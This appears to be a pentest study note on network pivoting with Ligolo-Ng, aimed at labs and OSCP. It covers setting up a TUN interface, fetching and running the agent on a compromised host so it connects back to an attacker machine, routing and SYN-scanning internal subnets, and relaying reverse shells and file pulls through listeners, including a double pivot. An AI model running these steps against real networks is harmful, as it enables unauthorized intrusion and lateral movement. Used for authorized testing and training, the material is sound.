# Ligolo-Ng — Modern TUN Pivoting (no proxychains)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ PIVOT_HUB]]  ·  [[🔄 00_PIVOT_WORKFLOW]]

> [!TLDR]
> **WHEN:** You have code-exec on a dual-homed host and want the internal subnet to feel *native* — real `nmap -sS`, ICMP, full tooling, **no proxychains tax**.
> **FLOW:** PROXY (Kali) → DROP AGENT (pivot) → AGENT CONNECTS BACK → `session` → route subnet → `tunnel_start` → attack directly
> **PRIMARY CHECKS:** proxy up (`ligolo-proxy --selfcert`) → agent connected → `ifconfig` shows the new subnet → route added → `ping` works
> **GOAL:** A kernel-level route into the target network so every tool works unmodified, plus reverse listeners for file transfer & shells.

---

## 🎯 OBJECTIVE
Use Ligolo-Ng's TUN interface so internal hosts are reachable as if you were on-LAN. This beats SOCKS for speed and compatibility (SYN scans, ICMP, UDP all work).

> [!oracle] Why Ligolo over SSH/Chisel SOCKS
> SOCKS can't do SYN scans, ICMP, or UDP, and every tool must be proxy-aware. Ligolo gives you a **real network interface** → the OS routes it → **everything just works**.

---

# 🔎 01 — SETUP (one-time, on Kali)
```bash
# Create & bring up the tun interface Ligolo routes through
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
```

> [!CHECK] Prereqs
> - Two matched binaries: `proxy` (Kali) + `agent` (target OS/arch — linux/amd64, windows/amd64…). ✅
> - Target can reach your Kali on the proxy port (default **11601/tcp**). ✅

---

# 💥 02 — LAUNCH

> [!example] Scenario
> Foothold on Ubuntu `ignite` which also sits on `192.168.147.0/24`. You want that subnet from Kali (`192.168.1.17`).

### Step 1 — Proxy (Kali)
```bash
ligolo-proxy --selfcert            # self-signed TLS, listens on :11601
```

### Step 2 — Agent (on the pivot)
```bash
# Serve the agent from Kali:  python3 -m http.server 8000
wget http://192.168.1.17:8000/agent
chmod +x agent
./agent -connect 192.168.1.17:11601 -ignore-cert
```
```powershell
# Windows pivot
.\agent.exe -connect 192.168.1.17:11601 -ignore-cert
```

### Step 3 — Take the session & route the subnet (in ligolo-proxy)
```text
session                 # pick the connected agent
ifconfig                # read the agent's interfaces → find the internal subnet
```

> [!forge] Easiest path — `autoroute`
> ```text
> autoroute             # select 192.168.147.128/24, name the tun (e.g. "ignite")
> ```
> Autoroute reads the agent's routes, creates the TUN, adds kernel routes, and starts the tunnel in one go.

> [!forge] Manual path (full control)
> ```text
> interface_create --name "rajinternal"
> session
> ifconfig
> interface_add_route --name rajinternal --route 192.168.147.0/24
> tunnel_start --tun rajinternal
> ```

> [!CHECK] Verify the pivot is live
> ```bash
> ping 192.168.147.129
> nmap -sS 192.168.147.0/24       # SYN scan works — no proxychains!
> ```

---

# 🎯 03 — LOOPBACK-ONLY SERVICES (240.0.0.1 trick)
> [!WHEN] A service is bound to `127.0.0.1` on the pivot (e.g. an internal admin panel)
```text
ip route add 240.0.0.1/32 dev ligolo     # 240.0.0.1 = "the agent's localhost"
```
```bash
nmap 240.0.0.1 -sV
# browse http://240.0.0.1:8080
```

---

# 🔁 04 — LISTENERS (reverse file transfer & shells)
> [!example] Scenario A — internal host must pull a file from *your* Kali
```text
listener_add --addr 0.0.0.0:8082 --to 0.0.0.0:8081
# On pivot/internal:  wget http://<pivot_ip>:8082/linpeas.sh   →   lands on Kali:8081
```
```bash
# Kali serves on 8081
python3 -m http.server 8081
```

> [!example] Scenario B — catch a reverse shell from deep inside
```text
listener_add --addr 0.0.0.0:4443 --to 0.0.0.0:1234
```
```bash
rlwrap nc -lvnp 1234                       # internal shell -> pivot:4443 -> Kali:1234
```
```text
listener_list        # audit
listener_stop --id 0 # remove
```

---

# 🌐 05 — DOUBLE PIVOT (second hop)
> [!labyrinth] Chaining a second network behind the first pivot
> 1. On pivot-1, relay so host-2 can reach the proxy:
> ```text
> listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:11601
> ```
> 2. On host-2, point the agent at pivot-1's relay:
> ```text
> ./agent.exe -connect 192.168.147.128:4444 -ignore-cert
> ```
> 3. Back in the proxy, switch and route the new subnet:
> ```text
> session          # select agent-2
> autoroute        # e.g. 169.254.0.0/16, tun "internal2"
> ```

---

# 🧹 06 — TEARDOWN
> [!WARNING] Leave no stale routes/interfaces behind (and don't strand your own session)
```text
tunnel_list   ; tunnel_stop
listener_list ; listener_stop
route_list    ; route_del
iflist        ; ifdel --id 0
kill          # disconnect a remote agent
```

> [!hubris] ⚖️ OPSEC
> The agent is a persistent outbound TLS connection — monitored networks notice long-lived beacons. `--selfcert` means no cert validation; fine for labs/OSCP, a flag for real engagements.

---

## 🔗 Related
- 🔐 No-binary option → [[🔐 02_SSH_Tunneling]]  ·  🧅 When TUN is blocked → [[🧅 04_Chisel]]
- 📋 Pick-a-tool → [[📋 06_Port-Forwarding-Cheatsheet]]  ·  🐚 Catch shells → [[🔄 00_Shell_Workflow]]
- Command-only quick ref (existing) → [[Ligolo-NG============COMMANDS]]

> [!INFO] 🗂️ Navigation
> 🏛️ [[🏛️ HOME]] · [[🗂️ PIVOT_HUB]] · [[🔄 00_PIVOT_WORKFLOW]]
